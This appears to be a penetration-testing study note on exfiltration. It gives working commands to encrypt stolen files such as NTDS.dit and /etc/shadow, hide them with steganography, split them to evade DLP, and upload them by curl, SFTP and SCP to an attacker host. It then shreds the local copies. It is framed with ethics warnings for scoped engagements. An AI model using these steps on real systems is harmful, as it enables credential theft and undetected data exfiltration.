# Protected File Transfers — Post-Exploitation Data Exfiltration
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ FT_HUB]]

> [!TLDR]
> **WHEN:** You need to exfiltrate highly sensitive data (e.g., NTDS.dit, credentials, PII, network diagrams) and must prevent interception, DLP triggering, or accidental data leakage.
>
> **FLOW:** ASSESS DATA → SELECT ENCRYPTION METHOD → ENCRYPT → VERIFY INTEGRITY → TRANSFER VIA SECURE CHANNEL → SECURELY DELETE LOCAL COPIES
>
> **PRIMARY CHECKS:** `openssl version` → `7z` → PowerShell execution policy → Available egress ports (443, 22)
>
> **GOAL:** Securely encrypt sensitive artifacts before transit, ensuring confidentiality and integrity while complying with professional and legal standards.

---

## 🎯 OBJECTIVE

Protect sensitive data acquired during a penetration test by applying strong cryptographic controls prior to exfiltration. This prevents data leakage, bypasses basic DLP (Data Loss Prevention) signature matching, and ensures professional responsibility. 

> [!WARNING]  
> **ETHICAL MANDATE:** Unless explicitly requested and scoped by the client, **do not exfiltrate real PII, financial data, or trade secrets.** For DLP/egress testing, always use generated dummy data that mimics the target's sensitive information.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Linux: Check available encryption tools
which openssl gpg 7z steghide

# Windows: Check available encryption tools
Get-Command 7z, cipher, Protect-CmsMessage -ErrorAction SilentlyContinue
```

## Manual

### Data Assessment
```bash
# Check file size (large files may need splitting)
ls -lh sensitive_data.zip
Get-Item sensitive_data.zip | Select-Object Length

# Check available disk space for encrypted copies
df -h /tmp
Get-PSDrive C | Select-Object Used,Free
```

### Egress & Protocol Availability
```bash
# Test secure egress ports
timeout 2 bash -c 'echo > /dev/tcp/172.16.5.200/443' && echo "HTTPS OPEN"
timeout 2 bash -c 'echo > /dev/tcp/172.16.5.200/22' && echo "SSH/SFTP OPEN"
```

> [!CHECK]  
> **Selection Criteria:**
> - **File Size:** > 100MB? Consider splitting or streaming encryption (`tar | openssl`).
> - **Environment:** Windows? Use PowerShell AES or 7-Zip. Linux? Use OpenSSL or GPG.
> - **DLP Evasion:** Standard extensions (`.zip`, `.exe`) may be blocked. Use custom extensions (`.aes`, `.bin`) or steganography.

---

# 🧭 02 — DECISION TREE

```text
                     SENSITIVE DATA ACQUIRED
                          │
                          ▼
                 What is the target OS?
                    │           │
                 WINDOWS        LINUX
                    │           │
                    ▼           ▼
              PowerShell AES   OpenSSL / GPG
              or 7-Zip         or 7-Zip
                    │           │
                    └─────┬─────┘
                          ▼
                 Is the file very large?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Split & Encrypt   Encrypt as single file
              (split + openssl) 
                    │           │
                    └─────┬─────┘
                          ▼
                 Is DLP highly restrictive?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Steganography    Standard Encrypted 
              (steghide)       Archive (.7z / .aes)
                    │           │
                    └─────┬─────┘
                          ▼
                 Transfer via Secure Channel
                 (HTTPS / SFTP / SCP)
                          │
                          ▼
                 Verify Hash & Securely Delete
```

---

# 💥 03 — EXPLOITATION (EXECUTION)

## Attack Vector 1 — Windows Encryption

> [!WHEN]  
> Operating on a Windows target where PowerShell is available, or 7-Zip is installed.

### Method A: PowerShell AES Encryption (Fileless/Custom)
```powershell
# 1. Define the Invoke-AESEncryption function (copy/paste or download)
# [Insert the Invoke-AESEncryption function from references here]

# 2. Import and Encrypt
Import-Module .\Invoke-AESEncryption.ps1
Invoke-AESEncryption -Mode Encrypt -Key "StrongUniqueKey123!" -Path .\ntds.dit
# Output: File encrypted to C:\htb\ntds.dit.aes

# 3. Decrypt (on attacker machine)
Invoke-AESEncryption -Mode Decrypt -Key "StrongUniqueKey123!" -Path .\ntds.dit.aes
```

### Method B: 7-Zip (If Installed)
```cmd
# Encrypt with AES-256 and a strong password
7z a -p"StrongUniqueKey123!" -mhe=on encrypted_archive.7z sensitive_data.txt

# Decrypt
7z x encrypted_archive.7z -p"StrongUniqueKey123!"
```

### Method C: Windows Built-in EFS (Cipher)
```cmd
# Encrypt a folder (ties to current user account, less portable)
cipher /e /s:C:\SensitiveFolder
```

---

## Attack Vector 2 — Linux Encryption

> [!WHEN]  
> Operating on a Linux target. OpenSSL is almost universally available.

### Method A: OpenSSL (Standard)
```bash
# Encrypt file (AES-256, PBKDF2, high iterations)
openssl enc -aes256 -iter 100000 -pbkdf2 -in /etc/shadow -out shadow.enc

# Decrypt file
openssl enc -d -aes256 -iter 100000 -pbkdf2 -in shadow.enc -out shadow_decrypted

# Encrypt with Base64 encoding (safer for text-based transfers)
openssl enc -aes256 -iter 100000 -pbkdf2 -in data.txt -base64 -out data.txt.b64.enc
```

### Method B: Streaming Archive Encryption (For Large Datasets)
```bash
# Encrypt and compress on the fly (no intermediate unencrypted archive)
tar czf - sensitive_folder/ | openssl enc -aes256 -iter 100000 -pbkdf2 -out encrypted_archive.tar.gz.enc

# Decrypt and extract on the fly
openssl enc -d -aes256 -iter 100000 -pbkdf2 -in encrypted_archive.tar.gz.enc | tar xzf -
```

### Method C: GPG (Symmetric)
```bash
# Encrypt with strong parameters
gpg --symmetric --cipher-algo AES256 --compress-algo 1 --s2k-mode 3 --s2k-digest-algo SHA512 --s2k-count 65536 data.txt

# Decrypt
gpg --decrypt data.txt.gpg > data.txt
```

---

## Attack Vector 3 — Advanced Evasion (Steganography & Splitting)

> [!WHEN]  
> DLP strictly blocks encrypted archives or large file transfers.

### Steganography (Hiding in Plain Sight)
```bash
# Install steghide (if not present, compile or use Python alternative)
sudo apt-get install steghide

# Hide encrypted file inside a legitimate image
steghide embed -cf cover_image.jpg -ef shadow.enc -p "StrongUniqueKey123!"

# Extract on attacker machine
steghide extract -sf cover_image.jpg -p "StrongUniqueKey123!"
```

### Split and Encrypt (Bypassing File Size Limits)
```bash
# 1. Split file into 10MB chunks
split -b 10M large_ntds.dit chunk_

# 2. Encrypt each chunk
for file in chunk_*; do
    openssl enc -aes256 -iter 100000 -pbkdf2 -in "$file" -out "$file.enc" -pass pass:"StrongUniqueKey123!"
    shred -u "$file"  # Securely delete unencrypted chunk
done

# 3. Transfer chunks, then reassemble and decrypt on attacker machine:
for file in chunk_*.enc; do
    openssl enc -d -aes256 -iter 100000 -pbkdf2 -in "$file" -out "${file%.enc}" -pass pass:"StrongUniqueKey123!"
done
cat chunk_* > large_ntds_restored.dit
```

---

## Attack Vector 4 — Secure Transfer Protocols

> [!WHEN]  
> The file is encrypted and ready for exfiltration.

### HTTPS (via Python Upload Server)
```bash
# Attacker: Start HTTPS upload server
python3 -m uploadserver 443 --server-certificate server.pem

# Target: Upload via cURL
curl -k -X POST https://172.16.5.200/upload -F 'files=@encrypted_archive.tar.gz.enc'
```

### SFTP / SCP (Encrypted Transit)
```bash
# Batch SFTP upload
echo "put encrypted_archive.tar.gz.enc" > sftp_batch.txt
sftp -b sftp_batch.txt user@172.16.5.200

# SCP with compression
scp -C encrypted_archive.tar.gz.enc user@172.16.5.200:/tmp/
```

---

# 🧪 04 — VERIFICATION

> [!WARNING]  
> **Never delete the original file until you have verified the encrypted version can be successfully decrypted and matches the original hash.**

### Hash Verification
```bash
# 1. Generate checksum of original
sha256sum original_data.txt > original.sha256

# 2. Decrypt the transferred file
openssl enc -d -aes256 -iter 100000 -pbkdf2 -in data.enc -out decrypted_data.txt

# 3. Verify integrity
sha256sum -c original.sha256
# Output: original_data.txt: OK
```

### Test Decryption (Dry Run)
```bash
# Verify password works before committing to transfer
echo "test data" | openssl enc -aes256 -iter 100000 -pbkdf2 -pass pass:"test123" | openssl enc -d -aes256 -iter 100000 -pbkdf2 -pass pass:"test123"
# Output: test data
```

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Standard deletion (`rm` or `del`) is recoverable. Sensitive data must be securely wiped.

### Secure Deletion (Linux)
```bash
# Overwrite and delete original unencrypted files
shred -vfz -n 3 original_data.txt

# Securely delete split chunks
shred -u chunk_*
```

### Secure Deletion (Windows)
```powershell
# Use cipher to wipe free space (if file was deleted normally)
cipher /w:C:\path\to\directory

# Or use PowerShell to overwrite (basic)
$file = "C:\temp\original_data.txt"
$fs = New-Object IO.FileStream($file, [IO.FileMode]::Open)
$fs.SetLength(0)
$fs.Close()
Remove-Item $file
```

### Key Management Cleanup
```bash
# Delete temporary password files
shred -u password.txt
Remove-Item password.txt
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
PROTECTED FILE TRANSFER
│
├── Sensitive data acquired?
│      └── YES → Is it real PII/Financial? → NO (Use dummy data for DLP tests)
│
├── Choose Encryption:
│      ├── Windows → PowerShell AES or 7-Zip
│      └── Linux → OpenSSL (streaming for large files) or GPG
│
├── DLP blocking archives?
│      └── YES → Steganography (steghide) or Split + Encrypt
│
├── Transfer via Secure Channel?
│      └── YES → HTTPS (uploadserver) or SFTP/SCP
│
├── Verify Integrity?
│      └── YES → sha256sum original == sha256sum decrypted
│
└── Cleanup?
       └── YES → shred original files → wipe keys → delete temp scripts
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Linux OpenSSL Encrypt|`openssl enc -aes256 -iter 100000 -pbkdf2 -in file.txt -out file.enc`|
|Linux OpenSSL Decrypt|`openssl enc -d -aes256 -iter 100000 -pbkdf2 -in file.enc -out file.txt`|
|Linux Stream Encrypt|`tar czf - folder/ \| openssl enc -aes256 -pbkdf2 -out archive.enc`|
|Linux GPG Symmetric|`gpg --symmetric --cipher-algo AES256 file.txt`|
|Windows 7-Zip Encrypt|`7z a -p"Password123!" -mhe=on archive.7z file.txt`|
|Linux Split File|`split -b 10M largefile.txt chunk_`|
|Linux Secure Delete|`shred -vfz -n 3 filename`|
|Verify Checksum|`sha256sum -c original.sha256`|
|Steghide Embed|`steghide embed -cf image.jpg -ef secret.txt -p "Password"`|
|Steghide Extract|`steghide extract -sf image.jpg -p "Password"`|

---

# 🛡️ 08 — DEFENSIVE & COMPLIANCE NOTES

|Consideration|Requirement|Mitigation / Best Practice|
|---|---|---|
|**Data Protection (GDPR/HIPAA)**|Encrypt PII/PHI at rest and in transit.|Use AES-256 with PBKDF2 (100k+ iterations). Never transfer raw PII without explicit written scope approval.|
|**DLP Evasion Testing**|Simulate exfiltration without leaking real data.|Generate synthetic data (e.g., FakeNameGenerator, mock credit cards) matching the client's schema.|
|**Key Management**|Prevent key leakage.|Never hardcode keys in scripts. Use unique, 16+ character passwords per engagement. Store in a secure password manager.|
|**Network Security**|Prevent transit interception.|Always prefer HTTPS, SFTP, or SCP over HTTP, FTP, or raw Netcat for final exfiltration.|
|**Forensic Cleanup**|Prevent data recovery post-engagement.|Use `shred` (Linux) or `cipher /w` (Windows) on all temporary unencrypted artifacts.|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "the data exists."**
> 
> The risk is **the mishandling of sensitive data during transit or at rest, leading to accidental leakage, DLP triggers, or legal/compliance violations.**

> [!TLDR]  
> **1. Assess data sensitivity → 2. Encrypt locally (OpenSSL/7-Zip/PowerShell) → 3. Verify decryption works → 4. Transfer via encrypted channel (HTTPS/SFTP) → 5. Verify hash match → 6. Securely shred (`shred`) original files.**

> [!WARNING]  
> **Never exfiltrate real client PII, financial records, or trade secrets unless it is the explicit, documented goal of the engagement.** When testing DLP, *always* use synthetically generated dummy data. A single data leak can result in severe legal, financial, and reputational damage to you, your employer, and the client.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ FT_HUB]]  ·  Manual home → [[README]]

